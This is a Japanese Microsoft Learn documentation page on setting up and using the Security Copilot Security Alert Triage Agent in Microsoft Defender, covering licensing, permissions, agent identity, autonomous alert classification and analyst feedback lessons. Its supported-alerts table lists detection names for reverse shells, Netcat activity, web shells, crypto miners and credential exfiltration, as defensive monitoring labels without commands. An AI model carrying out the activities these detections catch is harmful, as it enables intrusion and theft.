Security Operations Center (SOC) は、複数のワークロードにわたって大量のアラートを処理します。それぞれに異なるコンテキスト、シグナル、調査の深さが必要です。 これらのアラートの評価方法の違いにより、トリアージに関する一貫性のない決定が生じ、実際の脅威と誤ったアラームを区別する能力が低下する可能性があります。 その結果、リスクの高いアクティビティが見逃されたり遅れたりする可能性があります。アナリストは、最も重要なことに対処するのではなく、ノイズのフィルタリングに不均衡な時間を費やします。

Microsoft Security Copilotセキュリティ アラートトリアージ エージェントは、セキュリティ チームが大規模にアラートをトリアージするのに役立つ、Microsoft Defenderに埋め込まれた自律エージェントです。 サポートされているセキュリティ ワークロードに対して明確な判定を提供するために、AI 主導の動的推論が証拠全体に適用されます。 どのアラートが実際の攻撃を表し、どのアラートが誤検知であるかを特定することで、アナリストは、すべての決定をサポートする透過的で段階的な推論を使用して、実際の脅威の調査に集中できます。

この記事では、セキュリティ アラート トリアージ エージェントの概要、機能、およびアラートトリアージ機能について説明します。 エージェントを設定する前に、Security Copilotのプロビジョニング、統一RBACのアクティベーション、ワークロード固有のライセンスなど、Security Alert Triage Agentの前提条件を満たしていることを確認してください。 このビデオを見て、簡単なデモを見てください。

### セキュリティ アラート トリアージ エージェントのしくみ

セキュリティ アラートトリアージ エージェントは、サポートされているワークロードとアラートの種類全体でアラートを分類およびトリアージするMicrosoft DefenderのSecurity Copilot [エージェント](https://learn.microsoft.com/ja-jp/copilot/security/agents-overview)です。 エージェントの主な機能は次のとおりです。

- **自律トリアージ:** 高度なAIツールを用いてアラートを評価し、それが悪意ある活動か誤報かを段階的に人間の入力なしで判断します。
- **明確な根拠:** 分類の結論を記録し、自然言語や視覚グラフで裏付けとなる推論を提供し、各結論に至るための証拠も含む。
- **フィードバックに基づく学習:** サポートされているアラートタイプでは、エージェントは明示的に提供・承認されたアナリストのフィードバックを取り入れ、評価分析を調整できます。 この機能は現在、電子メールとコラボレーションのアラートでのみ使用できます。

### セキュリティ アラート トリアージ エージェントでサポートされるアラートの種類

セキュリティ アラート トリアージ エージェントは現在、Microsoft Defenderのアラートの種類の次のサブセットをサポートしています。 サポートされているアラートのセットは、時間の経過と同時に増加することが予想されます。

| アラートの種類 | アラート名 |
| --- | --- |
| **フィッシングを含むメールおよびコラボレーション アラート (一般提供)** | ユーザーによってマルウェアまたはフィッシングとして報告されたメール |
| **高重大度および中重大度のコンテナを含むクラウド アラート（プレビュー）** | すべてのクラウド アラートを表示する<br><br>- バックドア ユーティリティまたはプロキシ バイナリが検出される可能性がある (プレビュー)<br>- 実行中のプロセスからのバックドア インストールの可能性 (プレビュー)<br>- Base64 でエンコードされたコマンド ラインで検出された実行可能ファイルの可能性 (プレビュー)<br>- base64 でエンコードされたシェル スクリプトの実行の可能性 (プレビュー)<br>- Bash プロファイル ファイルへの通常とは異なるアクセス<br>- SSH サーバーがコンテナー内で実行されている (プレビュー)<br>- コマンド ラインでの不審な Cron 操作が検出されました<br>- デジタル通貨マイニングに関連付けられているプロセスが検出されました<br>- 可能性のある Cryptocoinminer のダウンロードが検出されました<br>- Kubernetes の暗号通貨マイナー プロセスの終了が検出されました (プレビュー)<br>- 検出された暗号化マイニング プールへのアクセスの可能性 (プレビュー)<br>- デジタル通貨マイニング関連の動作が検出されました<br>- パス トラバーサルを使用した Web サービスの悪用の可能性 (プレビュー)<br>- セキュリティ ツールの無効化の可能性が検出されました (プレビュー)<br>- コンテナーで実行されているブロックされたバイナリ ドリフト (プレビュー)<br>- コンテナーで実行されているドリフト バイナリが検出されました<br>- chattr を使用した疑わしいファイル属性の変更が検出されました (プレビュー)<br>- Kubernetes ノードで Docker ビルド操作が検出されました (プレビュー)<br>- クラウド メタデータ サービスへのアクセスが検出されました<br>- コマンド履歴ログの障害の可能性 (プレビュー)<br>- 検出された可能性のある攻撃ツール<br>- 可能な資格情報アクセス ツールが検出されました<br>- kubelet kubeconfig ファイルへのアクセスが検出されました<br>- 検出されたコンテナーから新しいLinux名前空間を作成しようとしています<br>- ネットワーク スキャン ツールが検出されました (プレビュー)<br>- sudo グループに追加されたアカウント<br>- OAST ドメインの使用状況が検出されました (プレビュー)<br>- Kubernetes 侵入テスト ツールが検出されました (プレビュー)<br>- Java ベースのプログラムの悪用の可能性が検出されました (プレビュー)<br>- 高い特権で実行されているコンテナー内のコマンド<br>- コマンド ラインで検出された不審なプロキシウェアまたはトラフィック収益化者<br>- React2Shell コマンドインジェクションの可能性が検出されました<br>- bash 履歴ファイルへの異常なアクセス<br>- リバースシェルの可能性が検出されました<br>- シークレット偵察の可能性が検出されました<br>- セキュリティ構成の改ざんの可能性が検出されました (プレビュー)<br>- セキュリティ プロセスの疑わしい終了が検出されました (プレビュー)<br>- 機密ファイルへのアクセスが検出されました<br>- Sha1-Hulud キャンペーンが検出されました: 資格情報を流出させる可能性のあるコマンド インジェクション (プレビュー)<br>- SSH 承認キー ファイルに通常とは異なる方法でアクセスするプロセス<br>- 一般的でない接続試行が検出されました<br>- 既知の悪意のあるソースからのファイルのダウンロードが検出されました<br>- 疑わしい PHP の実行が検出されました<br>- 外部 IP アドレスへのポート 転送の可能性<br>- DB プロセスによるプロセス呼び出しが検出されました<br>- Kubernetes ノードで検出された疑わしい Netcat アクティビティ (プレビュー)<br>- 検出されたログ改ざんアクティビティの可能性<br>- 疑わしいファイル タイムスタンプの変更<br>- 悪意のある Web シェルの可能性が検出されました<br>- Kubernetes API に対する疑わしい要求<br>- 検出された Web シェル アクティビティの可能性<br>- ワークロード ID トークンまたはサービス アカウント トークンへの疑わしいアクセスが検出されました<br>- 疑わしいフォルダーからバイナリを実行するためのアクセス許可がダウンロード後に付与されました (プレビュー)<br>- コンテナー内で実行されるコマンド ラインに疑わしい DNS が含まれている<br>- コンテナー内で実行されるコマンド ラインには、疑わしい IP アドレスが含まれています<br>- Microsoft Defender for Cloud Kubernetes マルウェア実行を検出 (プレビュー)<br>- Microsoft Defender for Cloud Kubernetes でのマルウェア実行がブロックされました (プレビュー) |
| **アイデンティティ アラート (プレビュー)** | すべての ID アラートを表示する<br><br>- パスワード スプレー<br>- BEC 関連の受信トレイ ルールの可能性<br>- パスワード スプレー攻撃の後に侵害されたアカウント |

### 前提条件

これらの前提条件は、エージェントがトリアージするアラートの種類に関係なく適用されます。

| 前提条件 | 詳細 |
| --- | --- |
| **Security Copilot** | **セキュリティ コンピューティング ユニット (SCU)** のプロビジョニングされた容量。 [Security Copilot の使用を開始する](https://learn.microsoft.com/ja-jp/copilot/security/get-started-security-copilot)を参照するか、[Microsoft Security Copilot の提供モデル](https://learn.microsoft.com/ja-jp/copilot/security/security-copilot-inclusion)の一部として SCU を利用する資格があるかどうかを確認してください。 |
| **Security Copilot プラグイン** | セキュリティ アラート トリアージ エージェントは、Microsoft Defender XDR、Microsoft 脅威インテリジェンス、セキュリティ アラート トリアージ エージェントの各プラグインを自動的にアクティブ化します。 詳細については、「[プラグインの概要 - Microsoft Security Copilot](https://learn.microsoft.com/ja-jp/copilot/security/plugin-overview)」を参照してください。 |
| **アラート チューニング ルール** | エージェントにトリアージさせたいアラートを解決してしまうチューニング ルールを無効にします。 エージェントは解決されたアラートをトリアージしません。 詳細については、「 [アラートの調整](https://learn.microsoft.com/ja-jp/defender-xdr/alert-tuning)」を参照してください。 |
| **Unified RBAC** | 統合されたロールベースのアクセス制御を有効にし、トリアージするアラートの種類に関連するワークロードをアクティブ化します。 詳細については、「 ワークロード固有の前提条件」を参照してください。 |
| **製品とライセンス** | エージェントがトリアージするアラートの種類に基づいて、特定の製品とライセンスが必要です。 詳細については、「 ワークロード固有の前提条件」を参照してください。 |

#### ワークロード固有の前提条件

次の前提条件は、エージェントがトリアージするアラートの種類によって異なります。

## [電子メールとコラボレーションのアラート](#tab/email-alerts)
メールやコラボレーションアラートのトリアージをエージェントに依頼する場合、以下の前提条件が適用されます。

###### 製品とライセンスの要件

電子メールとコラボレーションのアラートには、次の製品とライセンスが必要です。

- [Microsoft Defender for Office P2](https://learn.microsoft.com/ja-jp/office365/servicedescriptions/office-365-advanced-threat-protection-service-description)

###### 統一RBACの要件

Microsoft Defender XDR の統合 RBAC 設定で **Defender for Office 365** を有効にします。 詳細については、「[Microsoft Defender XDR設定でワークロードをアクティブ化する](https://learn.microsoft.com/ja-jp/defender-xdr/activate-defender-rbac#activate-in-microsoft-defender-xdr-settings)」を参照してください。

[Image: セキュリティアラートトリアージエージェントで有効にする必要がある Defender for Office 365 のトグルが表示された「統合ロールベースアクセス制御の有効化」ページのスクリーンショット。]

###### ユーザーが報告した設定を構成する

**Outlook で報告されたメッセージの監視**を有効にして、ユーザーが Microsoft Outlook で悪意のある可能性のあるメッセージを報告する方法を定義し、[**報告されたメッセージの送信先**] オプションのいずれかを選択します。

[Image: [レポートのOutlook] ボタンと報告されたメッセージの送信先の構成を示す [ユーザーから報告された設定] ページのスクリーンショット。]

詳細については、「[Microsoft Defender ポータルを使用してユーザーが報告した設定を構成する](https://learn.microsoft.com/ja-jp/defender-office-365/submissions-user-reported-messages-custom-mailbox)」を参照してください。

サード パーティの電子メール レポート ツールを使用している場合は、[サード パーティのレポート ツールのオプションを](https://learn.microsoft.com/ja-jp/defender-office-365/submissions-user-reported-messages-custom-mailbox)確認し、報告されたメッセージをMicrosoft Defenderと統合するためのベンダーの構成オプションを表示します。

###### アラート ポリシーを追加する

セキュリティ アラートトリアージ エージェントは、**ユーザーがマルウェアまたはフィッシングとして報告**した種類のアラートEmail含む電子メールおよびコラボレーション インシデントに対処します。

対応するアラート ポリシーが有効になっていることを確認します。 詳細については、[Microsoft Defender ポータルのアラート ポリシーに関するページを](https://learn.microsoft.com/ja-jp/defender-xdr/alert-policies)参照してください。

重要

セキュリティ アラートトリアージ エージェントは、 [アラートのチューニング](https://learn.microsoft.com/ja-jp/defender-xdr/alert-tuning)によって解決されたアラートをトリアージしません。 **自動解決 - ユーザーによってマルウェアまたはフィッシングとして報告されたメール** の組み込みアラート チューニング ルールと、このアラートを解決するカスタム チューニング ルールをすべて無効にしてください。

## [クラウド アラート](#tab/cloud-alerts)
クラウドアラートのトリアージを有効にする際には、以下の前提条件が適用されます。

###### 製品とライセンスの要件

クラウド アラートトリアージには、次の製品とライセンスが必要です。

- [Microsoft Defender for Cloud](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/defender-for-cloud-introduction)
- [Microsoft Defender for Containers (Microsoft Defender for Cloudの一部)](https://learn.microsoft.com/ja-jp/azure/defender-for-cloud/defender-for-containers-deployment-overview)

###### 統一RBACの要件

クラウド アラートの統合 RBAC は自動的に有効になります。 追加のアクティブ化は必要ありません。

一般的な前提条件を超えて追加の構成は必要ありません。

## [ID アラート](#tab/identity-alerts)
アイデンティティアラートトリアージを有効にする際には、以下の前提条件が適用されます。

###### 製品とライセンスの要件

ID アラートトリアージには、次の製品とライセンスが必要です。

- [Entra ID P2ライセンス](https://learn.microsoft.com/ja-jp/entra/fundamentals/licensing)
- [Microsoft Defender for Identity](https://learn.microsoft.com/ja-jp/defender-for-identity/what-is)
- [Microsoft Defender for Cloud Apps](https://learn.microsoft.com/ja-jp/defender-cloud-apps/what-is-defender-for-cloud-apps)

###### 統一RBACの要件

**Microsoft Defender for Identity** と **Microsoft Defender for Cloud Apps** を Microsoft Defender の統一 RBAC 設定で有効化してください。 詳細については、「[Microsoft Defender 設定のワークロードを有効化](https://learn.microsoft.com/ja-jp/defender-xdr/activate-defender-rbac#activate-in-microsoft-defender-xdr-settings)」を参照してください。

[Image: ID と Cloud Apps の設定を使用した統合 RBAC のアクティブ化を示すMicrosoft Defender XDRの [アクセス許可とロール] ページのスクリーンショット。]

---

### 必要なユーザーアクセス許可

セキュリティ アラート トリアージ エージェントと対話するユーザーには、次のアクセス許可が必要です。

| ユーザー操作 | 必要なアクセス許可 |
| --- | --- |
| **エージェントの結果を表示** | 「セキュリティ アラート トリアージ エージェントに必要なアクセス許可」で説明されているように、エージェントと同等以上のアクセス許可。 |
| **エージェント設定を表示** | Defender ポータルの**セキュリティ オペレーション** アクセス許可グループの**セキュリティ Copilot (読み取り)** および **セキュリティ データの基礎 (読み取り)**。**OR** **Microsoft Entra ID** の**セキュリティ管理者**。 |
| **エージェント設定の管理** (セットアップ、一時停止、エージェントの削除、エージェントIDの管理) | **Microsoft Entra ID** の**セキュリティ管理者**。 |
| **フィードバックを通じてエージェントに教える** | 「セキュリティ アラート トリアージ エージェントに必要なアクセス許可」で説明されているように、エージェントと同等以上のアクセス許可。 |
| **フィードバック ページを表示する** | Security Copilot (読み取り)、セキュリティ データの基本 (読み取り)、および メール & コラボレーション メタデータ (読み取り) は、Defender ポータルの セキュリティ運用 権限グループに含まれます。**OR** **Microsoft Entra ID** の**セキュリティ管理者**。 |
| **フィードバックを拒否する** | **Microsoft Entra ID** の**セキュリティ管理者**。 |

Defenderポータルにおける統一RBACの詳細については、「[Microsoft Defender Unified Role-based Access Control (RBAC)](https://learn.microsoft.com/ja-jp/defender-xdr/manage-rbac)」をご覧ください。

### セキュリティ アラート トリアージ エージェントを設定する

必要なユーザー権限を確保し、エージェントの前提条件をすべて満たしているかを必ず確認してからエージェントをセットアップしてください。

#### セットアップを開始する

次の 2 つの方法のいずれかで、セキュリティ アラートトリアージ エージェントのセットアップ ウィザードを開きます。

- Microsoft Defender ポータルの **Incidents** キューで、[エージェントのセットアップ] を選択**します**。

    [Image: セキュリティアラートトリアージエージェント設定オプションが強調表示されたインシデントキューのスクリーンショット。]
- Microsoft Defenderでの [AI エージェントのデプロイ](https://learn.microsoft.com/ja-jp/defender-xdr/security-copilot-agents-defender#discover-and-deploy-agents-in-the-microsoft-defender-portal)に関するページで説明されているように、Microsoft Defender ポータルの Security Store から。 エージェントは、Security Store で **フィッシングトリアージ エージェント** として表示される場合がありますが、同じエージェントです。

「トリアージするアラートの種類を選択し、エージェントの ID とアクセス許可を割り当てる」の説明に従って、セットアップ ウィザードの手順に従います。

#### トリアージするアラートの種類を選択する

サポートされているアラートの種類の一覧から、エージェントがトリアージする アラートの種類を選択します。 アクセス許可とデータ スコープは、その選択内容によって異なります。

[Image: メール、クラウド、IDアラートのトグル、および「続行」および「戻る」ボタンを備えたエージェント対応アラートのスクリーンショット。]

#### エージェントの ID とアクセス許可を割り当てる

セットアップ ウィザードでは、エージェントに ID とその作業に必要なアクセス許可を割り当てる手順について説明します。

##### ID を割り当てる

エージェントが動作するには ID が必要です。 ウィザードでは、2 つの ID の種類のいずれかを選択するように求められます。

[Image: セキュリティアラートトリアージエージェントセットアップウィザードの「新しいIDの選択」画面のスクリーンショット。]

選択：

- **新しいエージェントIDの作成(推奨)** - 新しいMicrosoft Entra エージェント IDを自動的に作成します。 Microsoft Entraは、AI エージェント専用のエージェント ID を作成します。 エージェント ID を使用すると、アクセススコープが設定され、セキュリティで保護され、管理が容易になります。 詳細については、「 [エージェント ID とは」を](https://learn.microsoft.com/ja-jp/entra/agent-id/identity-platform/what-is-agent-id)参照してください。

    または
- **既存のユーザーアカウントを設定** - 既存のユーザーアカウントをエージェントIDとして割り当てます。 エージェントは、ユーザー アカウントのアクセスとアクセス許可を継承します。 この ID オプションを使用するには、自分で ID を作成し、エージェントがセットアップする前に 必要なアクセス許可を 割り当てる必要があります。 ユーザー アカウントの作成については、「 [新しいユーザーの作成](https://learn.microsoft.com/ja-jp/entra/fundamentals/how-to-create-delete-users#create-a-new-user)」を参照してください。

    エージェントをアカウントに接続する場合は、アカウントの有効期限を長く設定し、その認証状態を注意深く監視して、エージェントの継続的な操作を確実に行うことをお勧めします。 認証の有効期限が切れた場合、エージェントは更新されるまで機能を停止します。

    エージェントの指定されたユーザー ID は、長期的なバックグラウンド操作をサポートしていないため、PIM または TAP と互換性がありません。

    ヒント

    エージェントに最低限必要なアクセス許可を持つ専用 ID アカウントを使用します。 アカウントを作成するときは、*セキュリティ アラート トリアージ エージェント*などの個別の表示名を割り当てて、Microsoft Defender ポータルで簡単に識別できます。

    **Security Copilot の条件付きアクセスポリシーを設定し**、エージェントがそのために作成されたユーザーアカウントに基づいて動作できるようにします。 詳細については、「[Microsoft Security Copilotの条件付きアクセス ポリシーのトラブルシューティング](https://learn.microsoft.com/ja-jp/entra/identity/conditional-access/troubleshoot-security-copilot-policies)」を参照してください。

注:

「エージェント設定の編集」の説明に従って、セットアップ後に エージェント ID を変更できます。

##### アクセス許可の割り当て

[最小特権の原則に](https://learn.microsoft.com/ja-jp/entra/identity-platform/secure-least-privileged-access)合わせて、セキュリティ アラート トリアージ エージェントがタスクを実行するために必要なアクセス許可のみをエージェント ID に割り当てることをお勧めします。

- エージェント ID を使用する場合、ドロップダウンには、組織内でエージェントに必要な権限を持つロールのみが表示されます。 organizationで既存のロールを選択するか、適切なロールがまだ設定されていない場合は、必要なアクセス許可を持つ新しいロールを自動的に作成します。

    [Image: セキュリティアラートトリアージエージェントセットアップウィザードの「新しいエージェントID作成」画面のスクリーンショット。]
- 既存のユーザー アカウントを使用する場合は、セットアップ中にエージェント ID を割り当てる前に、その ID に 必要なアクセス許可 を割り当てる必要があります。セットアップ ウィザードではこれを行うことはできません。

    [Image: セキュリティアラートトリアージエージェントセットアップウィザードの「既存のユーザーアカウントで接続」画面のスクリーンショット]

###### セキュリティ アラート トリアージ エージェントに必要なアクセス許可

セキュリティ アラート トリアージ エージェントには、必要なデータにアクセスしてそのトリアージ機能を実行するための特定のアクセス許可が必要です。 必要なアクセス許可は、エージェントが操作するアラートの種類と関連する製品によって異なります。

次の表は、各アラートの種類に必要なアクセス許可とデータ スコープをまとめたものです。

| アラートの種類 | アクセス許可 | データ スコープ |
| --- | --- | --- |
| **フィッシング詐欺を含む電子メールとコラボレーションのアラート** | Security Copilot (閲覧)、セキュリティ データの基本情報 (閲覧)、アラート (管理)、メールとコラボレーションのメタデータ (閲覧)、メールとコラボレーションのコンテンツ: アラートに関連付けられたメール (閲覧) | Microsoft Defender for Office 365 |
| **コンテナーを含むクラウド アラート** | Security Copilot (読み取り)、セキュリティ データの基本 (読み取り)、アラート (管理) | Microsoft Defender for Cloud |
| **ID アラート** | Security Copilot (読み取り)、セキュリティ データの基本 (読み取り)、アラート (管理) | Microsoft Defender for IdentityとMicrosoft Defender for Cloud Apps |

これらのアクセス許可は、[ **セキュリティ操作** のアクセス許可] グループにあります。

[Image: アラートトリアージに必要な権限のスクリーンショット]

ロールを手動で作成するには:

1. 関連する統合 RBAC ワークロードがアクティブ化されていることを確認して、エージェントが包括的なコンテキストでアラートを効果的に分析できるようにします。 「ワークロード固有の前提条件」の手順に従います。
2. 必要な権限を持つ[ロールを作成する](https://learn.microsoft.com/ja-jp/defender-xdr/create-custom-rbac-roles#create-a-custom-role)か、これらの権限を持つ既存ロールをエージェントに割り当てます。

    セキュリティ アラートトリアージ エージェントに関連付ける サポートされているアラート に基づいて、関連するすべてのデータ ソースへのアクセス権をロールに付与してください。

    [Image: セキュリティアラートトリアージに必要なデータソースのスクリーンショット]
3. エージェント ID にロールを割り当てます。

重要

エージェントにアクセス許可を割り当てた後、エージェントを監視するユーザー グループに、そのアクティビティと出力を監視するための同等以上のアクセス許可があることを確認します。 これを行うには、ユーザー グループのアクセス許可を、Microsoft Defender ポータルの [アクセス許可] ページでエージェントと比較します。

### セキュリティ アラート トリアージ エージェントを使用する

エージェントは、セキュリティ チームがサポートされているアラートを自動的にトリアージし、インシデントの分類と状態を更新することで、組織が毎日受け取る大量のアラートMicrosoft Defender管理するのに役立ちます。

#### エージェントのトリガーとフロー

セットアップ後、関連するアラートが作成されると、セキュリティ アラート トリアージ エージェントが自動的に実行されます。 エージェントは、高度な AI ツールとorganizationのコンテキストを使用してアラートを自律的に分析し、関連する脅威が悪意のある脅威か誤報かを判断します。

アラートが誤報と判断された場合、エージェントは誤検知として分類し、それに応じて解決します。 アラートが悪意があると見なされた場合、アラートは True Positive として分類され、関連するインシデントの状態は、アナリストが調査してさらなるアクションを実行するために開いたまま進行中です。

エージェントは、処理するすべてのアラートについて、対応するインシデントでの判定の詳細な説明を提供します。

#### エージェントとの共同作業

透明性を維持するために、エージェントはトリアージ プロセス中にインシデント フィールドを定期的に更新します。 トリアージが開始されると、エージェントはアラートを自身に割り当てます。 エージェントは、そのインシデント内のすべてのアラートにアクセスできる場合にのみ、対応するインシデントに **エージェント** タグを追加できます。 アナリストは、インシデント キューをフィルター処理して、エージェントによってタグ付けされたインシデントのみを表示できるため、監視と優先順位付けが簡素化されます。

重要

エージェントがインシデント内のすべてのアラートにアクセスできない場合、インシデントにはタグが付けられません。 エージェントのアクティビティもインシデント ページに表示されません。 エージェントの実行履歴は、 セキュリティアラートトリアージエージェントページで引き続き確認できます。

この問題を解決するには、エージェントの ID に割り当てられているアクセス許可を更新して、インシデント内のすべてのアラートにアクセスできるようにします。

ヒント

また、セキュリティ アラート トリアージ エージェントに割り当てた ID の名前を使用してインシデント キューをフィルター処理して、エージェントがアクティブに作業しているインシデントを確認することもできます。

アラートが真の脅威として識別されると、セキュリティ アラート トリアージ エージェントによって真陽性としてマークされ、アナリストは、確認された分類に基づいてインシデントをフィルター処理し、優先順位を付けることができるようになりました。

[Image: Security Alert Triage Agent タグでフィルタリングされたインシデントキューのスクリーンショット]

#### アラートトリアージの透明性と説明性

処理するアラートごとに、セキュリティ アラート トリアージ エージェントは、その判定の詳細な説明と意思決定ワークフローのグラフィカルな表現を提供します。

エージェントの結果を確認するには、次の手順に従います。

1. インシデント キューからインシデントを選択します。
2. インシデントページで **Tasks** パネルを開き、エージェントのアイコンが表示され、プロバイダーとしてエージェント名が記載されたエージェントのトリアージカードを探します。
3. [ **分類の表示** ]を選択して、エージェントが処理した各アラートの分類と補足説明を確認します。
4. エージェントが評決に到達するまでに行った手順を確認するには、「 **エージェントアクティビティの表示**」を選択します。 これはエージェントの最終アラート分類の背後にある論理を示しています。
5. **トリアージ**カードの**「その他のアクション」**(...) 省略記号を選択してエージェントの分類をクリップボードにコピーするか、**「エージェントの管理」**を選択してフィードバック管理を含むエージェントのページと構成を確認できます。

インシデントページの**「アクティビティ」**タブでエージェントのアクティビティを確認することもできます。 カテゴリが**Agent**のアクティビティでフィルタリングします。

インシデントページ外でも、エージェントの実行履歴を確認できます。 **Security Copilot**&gt;**Agents**に移動し、「セキュリティ アラート トリアージ エージェント」ページを開いて、**アクティビティ**で実行を選択します。

### フィードバックを通じてエージェントにorganizationのコンテキストを教える

重要

現在、フィードバック オプションは、メールとコラボレーションのアラートでのみ使用できます。

サポートされているアラートの種類の場合、アナリストは必要に応じて、複雑な構成を必要とせず、プレーンで自然な言語でエージェントの分類に関するフィードバックを提供できます。 承認されたユーザーは、フィードバックを確認し、評価し、それを明示的に適用して、エージェントが今後同様のアラートを分類する方法に影響を与えることができます。 この機能は現在、電子メールとコラボレーションのアラートでのみ使用できます。

複数のアラートがあるインシデントでは、対象となるアラートごとに個別にフィードバックを提供してください。 フィードバックは選択したアラートに適用され、インシデント全体に適用されるわけではありません。

フィードバックを提供し、エージェントに教えるために、次の手順に従います。

1. インシデント ページで **Tasks** パネルを開き、**トリアージ** カードを見つけて、**分類の表示** を選択します。
2. フィードバックを送りたい特定のメールまたはコラボレーションアラートの分類と理由を確認してください。 決定が組織の分類基準と一致しない場合は、そのアラートで「 **分類の変更** 」を選択してください。 または、[ **アラート]** タブでアラートを選択し、[ **アラートの管理**]を選択します。
3. [ **アラートの管理** ] ウィンドウで、[分類] ドロップダウン メニューから新しい **分類** を選択します。 次に、[この分類を変更した理由] フィールドに入力して **、変更の理由を** 指定します。 この手順では、監査のみを目的としてフィードバック管理ページに入力を記録します。 [このフィードバックを使用してエージェントを教える] を明示的に選択するまで、 **エージェントはこのフィードバックを使用して意思決定を**改善しません。 エージェントの指導にこのフィードバックを使用しないことを選択した場合は、[ **保存]** を選択できます。これは、エージェントのメモリに挿入せずにフィードバックのみを監査します。

    [Image: [アラートの管理] ウィンドウの [分類] フィールドと [フィードバック] フィールドが強調表示されているスクリーンショット]
4. フィードバックを適用するには、[ **このフィードバックを使用してエージェントに教える**] を選択します。 エージェントフィードバックを 書くベストプラクティス を活用して効果的なインプットを作成し、その後「 **フィードバック評価** 」を選択して、エージェントがフィードバックをどのようにレッスンに反映させ、結果があなたの意図に合致しているかを事前に確認できます。 さらに、フィードバック評価では、基本的な安全性チェックを実行して、適用されたフィードバックがエージェントが使用するために関連しており、以前のフィードバックと競合していないことを確認します。

    注:

    アラートごとに 1 回だけエージェントにフィードバックを提供でき、特に True Positive (フィッシング) または False Positive (悪意のない) を選択することで、メールとコラボレーションのアラートを分類する方法をエージェントに教えるためだけに使用できます。 ユーザーがアラートの分類を変更した後は、エージェントカードの **分類の変更** を使用できず、そのアラートについてエージェントに再度学習させることもできません。 **アラートを管理**から引き続きその分類を変更できます。 以前に提出されたフィードバックをレビューまたは却下するには、 エージェントのフィードバックページを使用してください。 レッスンを保存する前に、常にフィードバックを確認し、AI によって生成された応答を確認してください。
5. 結果が期待に応える場合は、エージェントのメモリにレッスンを挿入して、将来の決定に影響を与えることができます。 [ **保存] を** 選択してレッスンを保存し、該当する場合はエージェントのメモリにレッスンとして保存します。 すべてのフィードバックは監査目的で記録され、エージェントのメモリに追加されたレッスンは 、フィードバック管理ページで後で確認できます。

エージェントは、保存されたフィードバックを利用して、今後同様のアラートをトリアージして分類します。 フィードバックの特性に一致する関連アラートを受信すると、エージェントはこのフィードバックを適用して分類を決定し、意思決定プロセスのサポート証拠として組み込みます。

#### フィードバックを記述するためのベスト プラクティス

レッスンでは、エージェントがアラートが本物のフィッシング脅威か誤報かを判断するのに役立つ体系的なガイドラインが提供されます。 エージェントにフィードバックが効果的に組み込まれるようにするには、セキュリティ アラート トリアージ エージェントに入力を提供する際に、次のベスト プラクティスに従います。

1. **フィードバックが関連性があり、コンテキストに合っていることを確認します。** フィードバックは、現在レビュー中のメールにのみ関連する必要があります。 また、割り当てた更新された分類と一致する必要もあります。
2. **説明的で具体的である。** メールの特性を明確に説明します。 エージェントがコンテキストを理解するのに役立つ、電子メールの件名、メッセージ本文、送信者、受信者などの関連する詳細を指定します。 複数の詳細を含む特定のフィードバックにより、有効性が向上します。
3. **明確さと決定的性を確保します。** 漠然とした記述や普遍的な記述は避けてください。 明確で実用的なフィードバックを提供します。 決定的で明確な識別用語を使用します。
4. **以前のフィードバックと一致する。** エージェントを混乱させたり、決定の正確性を低下させたりする可能性のある矛盾を回避するために、新しいフィードバックが以前に提供されたものと一致していることを確認します。 以前に送信されたすべての入力は 、エージェントのフィードバック管理 ページで確認できます。
5. **エージェントによるフィードバックの解釈を確認します。** フィードバックを送信するときは、常にフィードバックが正確にレッスンに翻訳されていることを確認します。 レッスンに意図が反映され、元の入力との整合性が維持されていることを確認します。 AI によって生成された応答の有効性を確認して、シナリオに適用できることを確認します。

エージェントにフィードバックを書き込む方法の例を次に示します。

| 領域 | 適切に記述されたフィードバックの例 | 失敗につながる可能性があるフィードバックの例 | 比較 |
| --- | --- | --- | --- |
| 送信者に関するフィードバック | 特典プロバイダーからのメールは、"@benefits.company.com" から送信する必要があります。 | インシデントの 2 番目のアラートの送信者は正当ではありません。 | フィードバックは、現在のアラートとそのコンテキストの電子メールに関連している必要があります。 選択した分類 (フィードバックに明示的に記載されていない場合でも) に関連付けられ、同様の将来のアラートに使用されます。 |
| 送信者と電子メールの本文に関するフィードバック | ファイル共有またはドキュメント アクセスを提供する電子メールは、承認されたプロバイダー Contoso.com からのみ送信する必要があります。 | ファイル共有またはドキュメント アクセスを提供するメールは、承認されたプロバイダーからのみ送信する必要があります。 | 適切に記述されたフィードバックでは、特定の要件 (送信者ドメインなど) が明確に示されていますが、あいまいな参照 ("承認されたプロバイダー" など) には実用的な情報は含まれません。 |
| メールの件名に関するフィードバック | 件名に課金トランザクションの要求が含まれている電子メールは、organizationでは許可されず、フィッシングと見なされます。 | 対象に肯定的な自然感情がある場合は、正当です。 | 説明的で具体的なフィードバックは効果的に検証できますが、主観的なフィードバックは意図しない結果につながる可能性があります。 |
| 電子メール本文に関するフィードバック | 資格情報の検証を要求する電子メールには、特定のアカウントまたはサービスへの参照が含まれている必要があります。 詳細を含まない汎用の "アカウントの確認" 要求は、フィッシングとして扱う必要があります。 | このメールはフィッシングとして扱う必要があります。 | 詳細情報を含むフィードバックは明確に理解される可能性が高くなりますが、詳細が不足しているフィードバックはさまざまな方法で解釈され、予測できない結果につながる可能性があります。 |
| 受信者とメール本文に関するフィードバック | このメールは複数の従業員に送信され、本文は受信者に、その内容を説明せずに "重要な添付ファイル" をダウンロードするように指示します。正当な電子メールでは常に添付ファイルの詳細が指定されます。 | 添付ファイルを含む大量の内部メールはフィッシングです。 | 正当なメールでよく見られる特定の不足している詳細を強調するフィードバックの方が効果的です。 広範な一般化 (大量の電子メール) やあいまいな用語 ("内部" など) を含むフィードバックは、真の肯定的な数が多すぎる可能性があります。 |
| 受信者とドメインに関するフィードバック | 新しい請負業者のオンボードメールは、正しい受信者に送信されるように、'v-' で始まるメール アドレスにのみ送信する必要があります。 | 請負業者のメールは通常とは異なって見えるので、フィッシングである可能性があります。 | 適切に記述されたフィードバックは、予想される受信者の形式を明確に定義しますが、優柔不断 ("可能性があります") で明確な識別基準が欠けている ("通常とは異なる" ように見える) フィードバックは、検出の信頼性を低下させます。 |

#### フィードバックエラーを解決する

エージェントがフィードバックを受け取ると、それをレッスンに変換します。 エージェントがフィードバックの解釈に成功しない場合は、エラーの原因を示す関連メッセージが表示されます。 エージェントから返されたメッセージに基づいて、これらのエラーに対処できます。

エージェントにフィードバックを書き込むときに発生する可能性があるエラーの例と、それらを解決する方法を次に示します。

| エラー メッセージ | 推奨される操作 |
| --- | --- |
